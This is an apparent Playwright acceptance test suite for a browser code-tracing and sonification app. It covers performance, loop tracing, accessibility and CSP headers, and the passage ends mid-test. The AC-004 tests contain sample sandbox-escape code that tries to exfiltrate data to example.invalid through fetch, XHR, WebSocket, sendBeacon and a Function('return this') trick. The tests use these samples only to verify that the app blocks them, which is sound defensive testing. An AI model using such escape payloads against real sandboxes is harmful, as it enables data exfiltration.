/**
 * T4.1: acceptance-criteria-mapped E2E suite (AC-001 .. AC-020) over the real production bundle.
 * Every test title starts with its AC id so a failure points straight at the criterion in
 * docs/product/PRD.md section 10.1. Measured values are attached as annotations and copied into
 * docs/KIRO_EVIDENCE.md. Nothing here is skipped, and no threshold is loosened to make it pass.
 */
import type { Page } from '@playwright/test';
import { expect, test } from '@playwright/test';
import { readFileSync, readdirSync, statSync } from 'node:fs';
import { join, relative } from 'node:path';
import type { GridRow } from './helpers';
import {
  PRESET,
  activeRow,
  choosePreset,
  cpuProfileText,
  openApp,
  openLanding,
  pyodideState,
  readRows,
  restarts,
  runTrace,
  seriousAxeViolations,
  settleAnimations,
  showView,
  spectrumPixels,
  summary,
  trackExternalRequests,
  workspace,
} from './helpers';

const grid = (page: Page) => page.getByTestId('trace-treegrid');
const note = (type: string, description: string): void => {
  test.info().annotations.push({ type, description });
};

/** Focus the editor and run with Ctrl+Enter (no mouse). Waits for the run to settle. */
async function runByKeyboard(page: Page): Promise<void> {
  await page.locator('#code-input').focus();
  await page.keyboard.press('Control+Enter');
  await expect(page.getByTestId('summary')).toBeVisible({ timeout: 20_000 });
  await expect(page.locator('#run-button')).toBeEnabled();
  await expect(page.getByTestId('run-status')).not.toHaveText(/Tracing/);
}

/** Type `code` into the editor, run it, and return the facts the AC-002 checks compare. */
async function traceCode(page: Page, code: string): Promise<{ events: number; hotspots: number; rows: GridRow[]; flameTotal: number | null }> {
  await page.locator('#code-input').fill(code);
  await runTrace(page);
  const s = await summary(page);
  const rows = await readRows(page);
  // The flame view's total work, in its own units (data-total on the figure; the caption gives shares, not totals).
  const total = await page.getByTestId('flame-radar').getAttribute('data-total').catch(() => null);
  const flameTotal = total === null ? null : Number(total);
  return { events: s.events, hotspots: s.hotspots, rows, flameTotal };
}

/** ARIA structure every visible row must satisfy (REQ-04.1). */
function expectTreegridInvariants(rows: readonly GridRow[]): void {
  expect(rows.length).toBeGreaterThan(0);
  rows.forEach((r, i) => {
    expect(r.level, `${r.frame} aria-level`).toBeGreaterThanOrEqual(1);
    expect(r.pos, `${r.frame} aria-posinset`).toBeGreaterThanOrEqual(1);
    expect(r.pos, `${r.frame} aria-posinset <= aria-setsize`).toBeLessThanOrEqual(r.size);
    const next = rows[i + 1];
    const showsChildren = next !== undefined && next.level > r.level;
    if (r.expanded === 'true') expect(showsChildren, `${r.frame} is expanded so its children follow`).toBe(true);
    else expect(showsChildren, `${r.frame} is a leaf or collapsed, so no children follow`).toBe(false);
  });
}

// ---------------------------------------------------------------------------------------------
// AC-001 and AC-002
// ---------------------------------------------------------------------------------------------

test.describe('AC-001 cold load and async warm-up', () => {
  test('AC-001: fresh-context load paints in < 2.0 s, Hunt 1 traces in < 100 ms while Pyodide warms, then Ready', async ({ page }) => {
    // Every Playwright test gets a brand-new browser context (no cache, cookies or storage), i.e. an incognito load.
    await openLanding(page, false);
    const fcp = await page.evaluate(
      () =>
        new Promise<number>((resolve, reject) => {
          const existing = performance.getEntriesByName('first-contentful-paint')[0];
          if (existing) return resolve(existing.startTime);
          const po = new PerformanceObserver((list) => {
            const entry = list.getEntriesByName('first-contentful-paint')[0];
            if (entry) {
              po.disconnect();
              resolve(entry.startTime);
            }
          });
          po.observe({ type: 'paint', buffered: true });
          setTimeout(() => reject(new Error('no first-contentful-paint entry within 10 s')), 10_000);
        }),
    );
    note('fcp-ms', fcp.toFixed(1));
    expect(fcp).toBeLessThan(2000);

    // The story page shows no engine status; it lives in the workspace toolbar.
    await expect(page.getByTestId('pyodide-pill')).toHaveCount(0);
    await page.locator('#open-workspace').click();
    await expect(workspace(page)).toBeVisible();
    // Pyodide is still warming in the background; the JS/TS trace must not wait for it.
    await expect(workspace(page).getByTestId('pyodide-pill')).toHaveAttribute('data-state', 'warming');
    await expect(page.locator('#run-button')).toBeEnabled();
    await runTrace(page);
    const workerMs = Number(await page.getByTestId('run-status').getAttribute('data-worker-ms'));
    const wallMs = Number(await page.getByTestId('run-status').getAttribute('data-wall-ms'));
    note('hunt1-worker-ms', String(workerMs));
    note('hunt1-wall-ms', String(wallMs));
    expect(workerMs).toBeLessThan(100);
    const s = await summary(page);
    expect(s.hotspots).toBeGreaterThan(0);
    expect(s.text).toContain('priceCart');

    expect(await pyodideState(page)).toBe('ready'); // Warming -> Ready (live CDN)
    await expect(page.getByTestId('pyodide-pill')).toHaveText('Python Engine: Ready');
  });
});

/** A tiny program whose loop bound is the knob the AC-002 and AC-017 tests turn. */
const loopSource = (bound: number): string => `function work(i) {
  return i * 2;
}

function crunch() {
  let total = 0;
  for (let i = 0; i < ${bound}; i++) {
    total += work(i);
  }
  return total;
}

crunch();
`;

test.describe('AC-002 live execution proportionality', () => {
  test('AC-002: editing the loop bound 12 -> 8 -> 4 shrinks steps, loop ticks, hotspots and the flame total in exact proportion', async ({ page }) => {
    await openApp(page);
    const t12 = await traceCode(page, loopSource(12));
    const t8 = await traceCode(page, loopSource(8));
    const t4 = await traceCode(page, loopSource(4));
    note('steps-12-8-4', `${t12.events} / ${t8.events} / ${t4.events}`);
    note('flame-total-12-8-4', `${t12.flameTotal} / ${t8.flameTotal} / ${t4.flameTotal}`);

    const crunch = (t: { rows: GridRow[] }) => t.rows.find((r) => r.frame === 'crunch')!;
    expect(crunch(t12).ticks).toBe(12);
    expect(crunch(t8).ticks).toBe(8);
    expect(crunch(t4).ticks).toBe(4);

    // Steps are exactly linear in the bound: each iteration costs the same number of steps.
    expect(t12.events).toBeGreaterThan(t8.events);
    expect(t8.events).toBeGreaterThan(t4.events);
    expect(t12.events - t8.events).toBe(t8.events - t4.events);
    expect(t12.events - t8.events).toBeGreaterThan(0);

    // The hotspot threshold is loopTicks >= 8, so 12 and 8 are hotspots and 4 is not.
    expect(crunch(t12).hotspot).toBe(true);
    expect(crunch(t8).hotspot).toBe(true);
    expect(crunch(t4).hotspot).toBe(false);
    expect(t12.hotspots).toBeGreaterThan(0);
    expect(t4.hotspots).toBe(0);

    // The flame view tracks the same work.
    expect(t12.flameTotal).not.toBeNull();
    expect(t12.flameTotal!).toBeGreaterThan(t8.flameTotal!);
    expect(t8.flameTotal!).toBeGreaterThan(t4.flameTotal!);
  });

  test('AC-002: commented-out and never-called loops emit 0 loop ticks', async ({ page }) => {
    await openApp(page);
    const t = await traceCode(
      page,
      `// for (let i = 0; i < 50; i++) {}
/* while (false) {} */
function neverCalled() {
  for (let i = 0; i < 20; i++) {}
}

function used() {
  return 1;
}

used();
`,
    );
    expect(t.rows.map((r) => r.frame)).toContain('used');
    expect(t.rows.map((r) => r.frame)).not.toContain('neverCalled');
    for (const r of t.rows) expect(r.ticks, `${r.frame} loop ticks`).toBe(0);
    expect(t.hotspots).toBe(0);
  });
});

// ---------------------------------------------------------------------------------------------
// AC-003 and AC-004
// ---------------------------------------------------------------------------------------------

test.describe('AC-003 circuit breaker', () => {
  test('AC-003: while (true) {} halts in <= 2500 ms and <= 5000 steps with a TraceLimitExceeded frame, and the UI stays responsive', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.stressLoop);
    const wall = await runTrace(page);
    const inRunWall = Number(await page.getByTestId('run-status').getAttribute('data-wall-ms'));
    note('js-halt-wall-ms', `click-to-result ${wall}, in-run ${inRunWall}`);
    expect(wall).toBeLessThanOrEqual(2500);

    const s = await summary(page);
    note('js-halt-steps', String(s.events));
    expect(s.halted).toBe(true);
    expect(s.events).toBeLessThanOrEqual(5000);
    expect(s.text).toContain('TraceLimitExceeded');
    await expect(page.getByTestId('limit-banner')).toBeVisible();
    await expect(page.getByTestId('run-status')).toHaveAttribute('data-watchdog', 'false'); // the step guard, not the watchdog
    expect(await restarts(page)).toBe(0);
    expect((await readRows(page)).some((r) => r.status === 'TraceLimitExceeded')).toBe(true);

    // The main thread answers immediately: a timer round-trips fast and the next run just works.
    const latency = await page.evaluate(() => new Promise<number>((resolve) => {
      const t = performance.now();
      setTimeout(() => resolve(performance.now() - t), 0);
    }));
    note('ui-timer-latency-ms', latency.toFixed(1));
    expect(latency).toBeLessThan(250);
    await choosePreset(page, PRESET.hunt1B);
    await runTrace(page);
    const after = await summary(page);
    expect(after.halted).toBe(false);
    expect(after.hotspots).toBe(0);
    await page.locator('#code-input').focus();
    await page.keyboard.press('End');
    await page.keyboard.type('// still typing');
    await expect(page.locator('#code-input')).toHaveValue(/still typing$/);
  });

  test('AC-003: Python def loop(n): return loop(n+1) and while True: pass both halt within <= 5000 steps and < 2500 ms', async ({ page }) => {
    await openApp(page);
    expect(await pyodideState(page)).toBe('ready');

    await choosePreset(page, PRESET.hunt2);
    const spiralWall = await runTrace(page);
    const spiral = await summary(page);
    note('python-spiral', `wall ${spiralWall} ms, ${spiral.events} steps`);
    expect(spiral.halted).toBe(true);
    expect(spiral.events).toBeLessThanOrEqual(5000);
    expect(spiral.text).toContain('TraceLimitExceeded');
    expect(spiralWall).toBeLessThan(2500);

    await page.locator('#language-select').selectOption('python');
    await page.locator('#code-input').fill('while True:\n    pass\n');
    const spinWall = await runTrace(page);
    const spin = await summary(page);
    note('python-while-true', `wall ${spinWall} ms, ${spin.events} steps`);
    expect(spin.halted).toBe(true);
    expect(spin.events).toBeLessThanOrEqual(5000);
    expect(spinWall).toBeLessThan(2500);
    await expect(page.getByTestId('run-status')).toHaveAttribute('data-watchdog', 'false');
    await expect(page.getByTestId('limit-banner')).toBeVisible();
  });
});

test.describe('AC-004 Worker network and DOM isolation', () => {
  test('AC-004: JS user code cannot reach fetch, XHR, WebSocket, EventSource, importScripts, window or document; 0 outbound requests', async ({ page }) => {
    await openApp(page);
    await pyodideState(page); // Pyodide's own downloads are legitimate; only requests made during the runs are measured
    const external = trackExternalRequests(page);
    const titleBefore = await page.title();
    await page.locator('#code-input').fill(`
const attempts = [];
function attempt(name, fn) {
  try { fn(); attempts.push(name + ':ESCAPED'); }
  catch (e) { attempts.push(name + ':blocked'); }
}
attempt('fetch', () => fetch('https://example.invalid/exfil'));
attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', 'https://example.invalid/xhr'); x.send(); });
attempt('websocket', () => new WebSocket('wss://example.invalid/ws'));
attempt('eventsource', () => new EventSource('https://example.invalid/es'));
attempt('importScripts', () => importScripts('https://example.invalid/a.js'));
attempt('beacon', () => navigator.sendBeacon('https://example.invalid/b', 'x'));
attempt('ctorFetch', () => Function('return this')().fetch('https://example.invalid/ctor'));
attempt('window', () => { window.__pwn = 1; });
attempt('document', () => { document.title = 'pwned'; });
attempt('localStorage', () => localStorage.setItem('pwn', '1'));
throw new Error('ATTEMPTS ' + attempts.join(','));
`);
    await runTrace(page);
    const err = (await page.getByTestId('user-error').textContent()) ?? '';
    for (const name of ['fetch', 'xhr', 'websocket', 'eventsource', 'importScripts', 'beacon', 'ctorFetch', 'window', 'document', 'localStorage']) {
      expect(err, name).toContain(`${name}:blocked`);
    }
    expect(err).not.toContain('ESCAPED');
    await page.waitForTimeout(500);
    expect(external.urls).toEqual([]);
    expect(await page.evaluate(() => (window as unknown as { __pwn?: number }).__pwn)).toBeUndefined();
    expect(await page.title()).toBe(titleBefore);
    expect(await page.evaluate(() => localStorage.getItem('pwn'))).toBeNull();
    note('js-escape-attempts', '10 blocked, 0 outbound requests, 0 window mutations');
  });

  test('AC-004: Python user code cannot import urllib or js (js.alert never runs); 0 outbound requests', async ({ page }) => {
    await page.addInitScript(() => {
      (window as unknown as { __alerts: number }).__alerts = 0;
      window.alert = () => {
        (window as unknown as { __alerts: number }).__alerts++;
      };
    });
    await openApp(page);
    expect(await pyodideState(page)).toBe('ready');
    const external = trackExternalRequests(page);
    await page.locator('#language-select').selectOption('python');
    await page.locator('#code-input').fill(`results = []
try:
    import js
    js.alert('pwned')
    results.append('js:IMPORTED')
except ImportError:
    results.append('js:blocked')
try:
    import urllib.request
    urllib.request.urlopen('https://example.invalid/x')
    results.append('urllib:IMPORTED')
except ImportError:
    results.append('urllib:blocked')
raise RuntimeError(','.join(results))
`);
    await runTrace(page);
    const err = (await page.getByTestId('user-error').textContent()) ?? '';
    expect(err).toContain('js:blocked');
    expect(err).toContain('urllib:blocked');
    expect(err).not.toContain('IMPORTED');
    await page.waitForTimeout(500);
    expect(external.urls).toEqual([]);
    expect(await page.evaluate(() => (window as unknown as { __alerts: number }).__alerts)).toBe(0);
  });

  test('AC-004: 0 eval( anywhere in apps/web/src, and new Function( only in the sandboxed js-tracer Worker', async () => {
    // The Worker is the sandbox: `new Function` runs user code there, never on `window` (AGENTS.md invariant 1).
    // The same exclusion is documented in docs/submission/compliance-checklist.md and apps/web/test/no-eval.test.ts.
    const ALLOWED_NEW_FUNCTION_FILE = 'workers/js-tracer.worker.ts';
    const src = join(process.cwd(), 'apps', 'web', 'src');
    const walk = (dir: string): string[] => readdirSync(dir).flatMap((name) => {
      const full = join(dir, name);
      return statSync(full).isDirectory() ? walk(full) : [full];
    });
    const files = walk(src);
    expect(files.length).toBeGreaterThan(20);
    let newFunctionInAllowedFile = 0;
    for (const file of files) {
      const rel = relative(src, file).replace(/\\/g, '/');
      const text = readFileSync(file, 'utf8');
      expect(text, `${rel} must not call eval()`).not.toMatch(/(window\.eval\b|\beval\s*\()/);
      const hits = text.match(/new\s+Function\s*\(/g)?.length ?? 0;
      if (rel === ALLOWED_NEW_FUNCTION_FILE) newFunctionInAllowedFile = hits;
      else expect(hits, `${rel} must not call new Function()`).toBe(0);
    }
    expect(newFunctionInAllowedFile, `${ALLOWED_NEW_FUNCTION_FILE} holds exactly the one sandbox call`).toBe(1);
  });
});

// ---------------------------------------------------------------------------------------------
// AC-006 and REQ-03.5
// ---------------------------------------------------------------------------------------------

test.describe('AC-006 live radar, mute, and REQ-03.5 lockstep cursor', () => {
  test('AC-006 / REQ-03.5: the radar is live while playing and flat under Mute (M); line, sonar and treegrid row step together', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.hunt1A);
    await runTrace(page);
    expect(await spectrumPixels(page), 'radar is flat before any audio').toBe(0);

    // --- Unmuted playback: sample the DOM while the cues play. ---
    await page.locator('#play-button').click();
    const playing = await page.evaluate(() => window.__echotrace!.lastSchedule!);
    const lineByRow = new Map(playing.cues.map((c) => [`tg-row-${c.nodeId}`, c.line] as const));
    let maxSpectrum = 0;
    let samples = 0;
    const mismatches: string[] = [];
    const seenLines = new Set<number>();
    const seenRows = new Set<string>();
    const deadline = Date.now() + 30_000;
    while (Date.now() < deadline) {
      // One evaluate per sample, so the highlighted line and the active row are read in the same instant.
      const snap = await page.evaluate(() => {
        const hl = document.querySelector('[data-testid="active-line-highlight"]');
        const active = document.querySelector('[role="treegrid"]')!.getAttribute('aria-activedescendant');
        return { line: hl ? Number(hl.getAttribute('data-line')) : null, row: active };
      });
      if (snap.line !== null && snap.row) {
        samples++;
        seenLines.add(snap.line);
        seenRows.add(snap.row);
        const cueLine = lineByRow.get(snap.row);
        if (cueLine !== undefined && cueLine !== snap.line) mismatches.push(`row ${snap.row}: highlight ${snap.line}, cue line ${cueLine}`);
      }
      maxSpectrum = Math.max(maxSpectrum, await spectrumPixels(page));
      if (await page.locator('#play-button').isEnabled()) break;
      await page.waitForTimeout(40);
    }
    note('radar-spectrum-pixels-playing', String(maxSpectrum));
    expect(maxSpectrum, 'AnalyserNode drives the radar while playing').toBeGreaterThan(20);
    expect(samples).toBeGreaterThan(2);
    expect(seenLines.size).toBeGreaterThan(2);
    expect(seenRows.size).toBeGreaterThan(2);
    expect(mismatches).toEqual([]);

    const log = await page.evaluate(() => window.__echotrace!.cursorLog);
    const schedule = await page.evaluate(() => window.__echotrace!.lastSchedule!);
    expect(log.length).toBe(schedule.cues.length);
    expect(log.map((e) => e.nodeId)).toEqual(schedule.cues.map((c) => c.nodeId)); // cue order preserved
    for (const entry of log) {
      expect(entry.line).toBeGreaterThanOrEqual(1);
      expect(entry.emitLagMs).toBeLessThanOrEqual(32);
    }
    const commits = log.filter((e) => e.commitLagMs !== null).map((e) => e.commitLagMs as number);
    expect(commits.length).toBeGreaterThan(0);
    note('cursor-lag-ms', `emit <= ${Math.max(...log.map((e) => e.emitLagMs)).toFixed(1)}, commit <= ${Math.max(...commits).toFixed(1)} over ${log.length} cues`);
    expect(Math.max(...commits)).toBeLessThanOrEqual(32);

    // --- Mute All (M): the same playback now leaves the radar flat. ---
    await page.keyboard.press('m');
    await expect(page.locator('#mute-toggle')).toHaveAttribute('aria-pressed', 'true');
    // The analyser smooths over time, so bars from the unmuted run fade for a moment. Muting must bring the radar to flat...
    await expect.poll(() => spectrumPixels(page), { timeout: 5000, message: 'radar settles flat after Mute' }).toBe(0);
    // ...and it must stay flat while a muted run plays.
    await page.locator('#play-button').click();
    let mutedSpectrum = 0;
    const mutedDeadline = Date.now() + 30_000;
    while (Date.now() < mutedDeadline) {
      mutedSpectrum = Math.max(mutedSpectrum, await spectrumPixels(page));
      if (await page.locator('#play-button').isEnabled()) break;
      await page.waitForTimeout(40);
    }
    note('radar-spectrum-pixels-muted', String(mutedSpectrum));
    expect(mutedSpectrum).toBe(0);
    // Eyes-Free users keep the visual and structural cursor even when muted.
    expect((await page.evaluate(() => window.__echotrace!.cursorLog.length)) > 0).toBe(true);
  });
});

// ---------------------------------------------------------------------------------------------
// AC-007, AC-008, AC-019
// ---------------------------------------------------------------------------------------------

test.describe('AC-007 keyboard-only treegrid', () => {
  test('AC-007: the whole flow (run, Arrow*, Alt+Arrow*, Home/End, Enter, Space) needs 0 mouse events', async ({ page }) => {
    await page.addInitScript(() => {
      const w = window as unknown as { __mouseEvents: number };
      w.__mouseEvents = 0;
      for (const type of ['mousedown', 'mouseup', 'click', 'dblclick', 'pointerdown', 'pointerup', 'contextmenu']) {
        window.addEventListener(type, () => w.__mouseEvents++, true);
      }
    });
    await openApp(page);
    await runByKeyboard(page);
    await grid(page).focus();
    await expect(grid(page)).toHaveAttribute('aria-label', 'Execution Trace Call Tree');
    expectTreegridInvariants(await readRows(page));

    const start = await activeRow(page);
    expect(start.level).toBe(1);
    await page.keyboard.press('ArrowDown');
    expect((await activeRow(page)).level).toBe(2);
    await page.keyboard.press('End');
    const last = await activeRow(page);
    expect(last.id).not.toBe(start.id);
    await page.keyboard.press('Home');
    expect((await activeRow(page)).id).toBe(start.id);

    await page.keyboard.press('ArrowLeft'); // collapse the root
    expect((await activeRow(page)).expanded).toBe('false');
    expect((await readRows(page)).length).toBe(1);
    expectTreegridInvariants(await readRows(page));
    await page.keyboard.press('ArrowRight'); // expand
    expect((await activeRow(page)).expanded).toBe('true');
    await page.keyboard.press('ArrowRight'); // into the first child
    expect((await activeRow(page)).level).toBe(2);

    await page.keyboard.press('Home');
    await page.keyboard.press('Alt+ArrowDown'); // next hotspot
    const hot = await activeRow(page);
    expect(hot.hotspot).toBe(true);
    await page.keyboard.press('Alt+ArrowUp'); // parent
    expect((await activeRow(page)).level).toBe(hot.level - 1);

    await page.keyboard.press('Home');
    const before = (await activeRow(page)).expanded;
    await page.keyboard.press('Enter');
    expect((await activeRow(page)).expanded).not.toBe(before);
    await page.keyboard.press('Space');
    expect((await activeRow(page)).expanded).toBe(before);
    expectTreegridInvariants(await readRows(page));

    expect(await page.evaluate(() => (window as unknown as { __mouseEvents: number }).__mouseEvents)).toBe(0);
  });
});

test.describe('AC-008 live region and speech hygiene', () => {
  test.beforeEach(async ({ page }) => {
    await page.addInitScript(() => {
      const log: string[] = [];
      (window as unknown as { __speech: string[] }).__speech = log;
      const synth = window.speechSynthesis;
      if (!synth) return;
      const speak = synth.speak.bind(synth);
      const cancel = synth.cancel.bind(synth);
      synth.speak = (u: SpeechSynthesisUtterance) => {
        log.push('speak');
        speak(u);
      };
      synth.cancel = () => {
        log.push('cancel');
        cancel();
      };
    });
    await openApp(page);
    await choosePreset(page, PRESET.hunt1A);
    await runTrace(page);
    await grid(page).focus();
  });

  test('AC-008: 20 rapid steps in <= 2 s give <= 2 settled polite updates (>= 170 ms apart) and 0 assertive regions', async ({ page }) => {
    await page.evaluate(() => {
      const el = document.querySelector('[data-testid="live-announcer"]')!;
      const w = window as unknown as { __live: Array<{ t: number; text: string }> };
      w.__live = [];
      new MutationObserver(() => w.__live.push({ t: performance.now(), text: el.textContent ?? '' })).observe(el, { childList: true, characterData: true, subtree: true });
    });
    await page.keyboard.press('Home');
    await page.waitForTimeout(400); // let the Home announcement settle, then measure the burst
    await page.evaluate(() => ((window as unknown as { __live: unknown[] }).__live.length = 0));

    // 20 keydowns, 90 ms apart (1.71 s from first to last), dispatched in the page so CDP latency adds no jitter.
    const burstMs = await page.evaluate(
      () =>
        new Promise<number>((resolve) => {
          const el = document.querySelector('[role="treegrid"]')!;
          const start = performance.now();
          let i = 0;
          const step = (): void => {
            const key = i % 2 === 0 ? 'ArrowDown' : 'ArrowUp'; // every keystroke moves a row (never clamped)
            el.dispatchEvent(new KeyboardEvent('keydown', { key, bubbles: true, cancelable: true }));
            if (++i < 20) setTimeout(step, 90);
            else resolve(performance.now() - start);
          };
          step();
        }),
    );
    await page.waitForTimeout(600);
    const final = await activeRow(page);
    const live = await page.evaluate(() => (window as unknown as { __live: Array<{ t: number; text: string }> }).__live);
    note('live-region-updates', `20 steps in ${burstMs.toFixed(0)} ms -> ${live.length} update(s)`);
    expect(burstMs).toBeLessThanOrEqual(2000);
    expect(live.length).toBeGreaterThanOrEqual(1);
    expect(live.length).toBeLessThanOrEqual(2);
    expect(live[live.length - 1]!.text).toContain(final.frame);
    for (let i = 1; i < live.length; i++) expect(live[i]!.t - live[i - 1]!.t).toBeGreaterThanOrEqual(170);

    expect(await page.locator('[aria-live="assertive"], [role="alert"]').count()).toBe(0);
    const politeness = await page.evaluate(() => [...document.querySelectorAll('[aria-live]')].map((e) => e.getAttribute('aria-live')));
    expect(politeness.length).toBeGreaterThan(0);
    expect(new Set(politeness)).toEqual(new Set(['polite']));
  });

  test('AC-008: speech is Off by default, S opts in with cancel() before every speak(), and M silences speech', async ({ page }) => {
    const speechLog = (): Promise<string[]> => page.evaluate(() => (window as unknown as { __speech: string[] }).__speech);
    await expect(page.locator('#speech-toggle')).toHaveAttribute('aria-pressed', 'false');
    for (let i = 0; i < 4; i++) {
      await page.keyboard.press('ArrowDown');
      await page.waitForTimeout(260);
    }
    expect((await speechLog()).filter((e) => e === 'speak')).toEqual([]);
    await expect(page.getByTestId('live-announcer')).not.toHaveText(''); // text still reaches the polite region

    await page.keyboard.press('s');
    await expect(page.locator('#speech-toggle')).toHaveAttribute('aria-pressed', 'true');
    await page.evaluate(() => ((window as unknown as { __speech: string[] }).__speech.length = 0));
    for (let i = 0; i < 3; i++) {
      await page.keyboard.press('ArrowUp');
      await page.waitForTimeout(300);
      await page.keyboard.press('ArrowDown');
      await page.waitForTimeout(300);
    }
    const spoken = await speechLog();
    expect(spoken.filter((e) => e === 'speak').length).toBeGreaterThanOrEqual(1);
    spoken.forEach((e, i) => {
      if (e === 'speak') expect(spoken[i - 1], 'speechSynthesis.cancel() precedes every speak()').toBe('cancel');
    });

    await page.keyboard.press('m');
    await expect(page.locator('#mute-toggle')).toHaveAttribute('aria-pressed', 'true');
    await page.evaluate(() => ((window as unknown as { __speech: string[] }).__speech.length = 0));
    await page.keyboard.press('ArrowDown');
    await page.waitForTimeout(400);
    expect((await speechLog()).filter((e) => e === 'speak')).toEqual([]);
  });
});

test.describe('AC-019 Eyes-Free Challenge Mode', () => {
  test('AC-019: B veils the source, Alt+ArrowDown lands on the hotspot, and lifting B highlights that same line', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.hunt1A);
    await runTrace(page);
    await grid(page).focus();
    const live = page.getByTestId('live-announcer');

    // 1. B on: the source is veiled, inert and unhighlighted; the tree stays live.
    await page.keyboard.press('b');
    await expect(page.getByTestId('eyes-free-curtain')).toBeVisible();
    await expect(page.locator('#eyes-free-toggle')).toHaveAttribute('aria-pressed', 'true');
    expect(await page.locator('.editor-inner').getAttribute('inert')).not.toBeNull();
    await expect(page.getByTestId('active-line-highlight')).toHaveCount(0);
    await expect(grid(page)).toBeVisible();

    // 2. Home, then Alt+ArrowDown lands on the hotspot while the source is still veiled.
    await page.keyboard.press('Home');
    await page.keyboard.press('Alt+ArrowDown');
    const hot = await activeRow(page);
    expect(hot.hotspot).toBe(true);
    expect(hot.frame).toBe('priceCart');
    expect(hot.line).toBe(11); // Hunt 1 Run A declares priceCart on line 11
    await expect(live).toContainText(/priceCart, line 11, \d+ steps, \d+ loop ticks, hotspot/);
    await expect(page.getByTestId('active-line-highlight')).toHaveCount(0); // still veiled

    // 3. Lift B: the source is back and the highlighted line is the hotspot line.
    await page.keyboard.press('b');
    await expect(page.getByTestId('eyes-free-curtain')).toHaveCount(0);
    await expect(page.locator('#eyes-free-toggle')).toHaveAttribute('aria-pressed', 'false');
    expect(await page.locator('.editor-inner').getAttribute('inert')).toBeNull();
    const highlight = page.getByTestId('active-line-highlight');
    await expect(highlight).toBeVisible();
    await expect(highlight).toHaveAttribute('data-line', String(hot.line));
    expect((await activeRow(page)).line).toBe(hot.line); // the focused treegrid row and the line agree
    expect((await activeRow(page)).id).toBe(hot.id);
    await expect(live).toContainText('Culprit');
    note('eyes-free', `Alt+ArrowDown -> ${hot.frame} line ${hot.line}; B lifted -> highlighted line ${await highlight.getAttribute('data-line')}`);
  });
});

// ---------------------------------------------------------------------------------------------
// AC-017, AC-018, AC-020
// ---------------------------------------------------------------------------------------------

test.describe('AC-017 Run A vs Run B', () => {
  test('AC-017: Compare plays Run A then Run B and shows fewer steps and 0 hotspots in Run B', async ({ page }) => {
    await openApp(page);
    await showView(page, 'Compare');
    await page.locator('#compare-button').click();
    const diff = page.getByTestId('diff-summary');
    await expect(diff).toBeVisible({ timeout: 20_000 });
    await expect(page.locator('#play-button')).toBeEnabled({ timeout: 30_000 }); // playback finished

    const text = (await diff.textContent()) ?? '';
    const steps = /Steps (\d+) -> (\d+)/.exec(text);
    const hotspots = /hotspots (\d+) -> (\d+)/.exec(text);
    expect(steps, text).not.toBeNull();
    expect(hotspots, text).not.toBeNull();
    note('compare', text.trim());
    expect(Number(steps![2])).toBeLessThan(Number(steps![1]));
    expect(Number(hotspots![1])).toBeGreaterThan(0);
    expect(Number(hotspots![2])).toBe(0);

    const chips = page.getByRole('group', { name: 'Change from Run A to Run B' });
    await expect(chips.locator('.diff-chip', { hasText: 'Steps' })).toHaveClass(/diff-better/);
    await expect(chips.locator('.diff-chip', { hasText: 'Hotspots' })).toContainText('-');

    const runs = await page.evaluate(() => window.__echotrace!.cursorLog.map((e) => e.run));
    expect(runs.indexOf('B')).toBeGreaterThan(runs.lastIndexOf('A'));
    expect(runs.includes('A')).toBe(true);
  });
});

test.describe('AC-017 previous run vs current edit (FR-013)', () => {
  test('AC-017: the run before an edit is saved automatically, and Compare previous run plays it, a 300 ms gap, then the edit', async ({ page }) => {
    await openApp(page);
    await showView(page, 'Compare');
    const compare = page.locator('#compare-previous-button');
    await expect(compare).toBeDisabled(); // nothing to compare yet

    await page.locator('#code-input').fill(loopSource(12));
    await runTrace(page);
    await expect(compare).toBeDisabled(); // only one run so far
    const before = await summary(page);
    await page.locator('#code-input').fill(loopSource(4));
    await runTrace(page);
    const after = await summary(page);
    await expect(compare).toBeEnabled();
    expect(after.events).toBeLessThan(before.events);

    await compare.click();
    const diff = page.getByTestId('diff-summary');
    await expect(diff).toBeVisible({ timeout: 20_000 });
    await expect(diff).toContainText('Previous run vs current run');
    await expect(page.locator('#play-button')).toBeEnabled({ timeout: 30_000 });
    const text = (await diff.textContent()) ?? '';
    expect(text).toContain(`Steps ${before.events} -> ${after.events}`);
    expect(text).toMatch(/hotspots [1-9]\d* -> 0/);
    note('compare-previous', text.trim());

    const schedule = await page.evaluate(() => window.__echotrace!.lastSchedule!);
    const a = schedule.cues.filter((c: { run?: string }) => c.run === 'A');
    const b = schedule.cues.filter((c: { run?: string }) => c.run === 'B');
    expect(a.length).toBeGreaterThan(b.length); // the 12-iteration run has more cues than the 4-iteration run
    const lastA = a[a.length - 1]!;
    const gap = b[0]!.offsetMs - (lastA.offsetMs + lastA.durationMs);
    expect(gap).toBeGreaterThanOrEqual(300);
    expect(gap).toBeLessThan(340);
    await expect(page.locator('#code-input')).toHaveValue(loopSource(4)); // ends on the current edit
  });
});

test.describe('AC-014 shipped headers: CSP and static hosting', () => {
  const distAssets = (): string[] => readdirSync(join(process.cwd(), 'apps', 'web', 'dist', 'assets'));

  test('AC-014: the page, JS Worker and Python Worker each get exactly one least-privilege Content-Security-Policy', async ({ request }) => {
    const jsWorker = distAssets().find((f) => f.startsWith('js-tracer.worker-'))!;
    const pyWorker = distAssets().find((f) => f.startsWith('pyodide-tracer.worker-'))!;
    expect(jsWorker).toBeTruthy();
    expect(pyWorker).toBeTruthy();

    const page = (await request.get('/')).headers();
    const js = (await request.get(`/assets/${jsWorker}`)).headers();
    const py = (await request.get(`/assets/${pyWorker}`)).headers();
    for (const h of [page, js, py]) {
      const csp = h['content-security-policy'] ?? '';
      expect(csp, 'one CSP, not several joined together').not.toContain(', default-src');
      expect(h['x-content-type-options']).toBe('nosniff');
    }
    // The page can run no eval and no remote script.
    expect(page['content-security-policy']).toContain("script-src 'self';");
    expect(page['content-security-policy']).not.toContain('unsafe-eval');
    expect(page['content-security-policy']).toContain("frame-ancestors 'none'");
    // The JS Worker is the only place with eval (the sandbox), and it can reach nothing.
    expect(js['content-security-policy']).toContain("'unsafe-eval'");
    expect(js['content-security-policy']).toContain("connect-src 'none'");
    expect(js['content-security-policy']).toContain("worker-src 'none'");
    expect(js['content-security-policy']).not.toContain('jsdelivr');
    // The Python Worker may reach only the pinned Pyodide CDN.
    expect(py['content-security-policy']).toContain('connect-src https://cdn.jsdelivr.net');
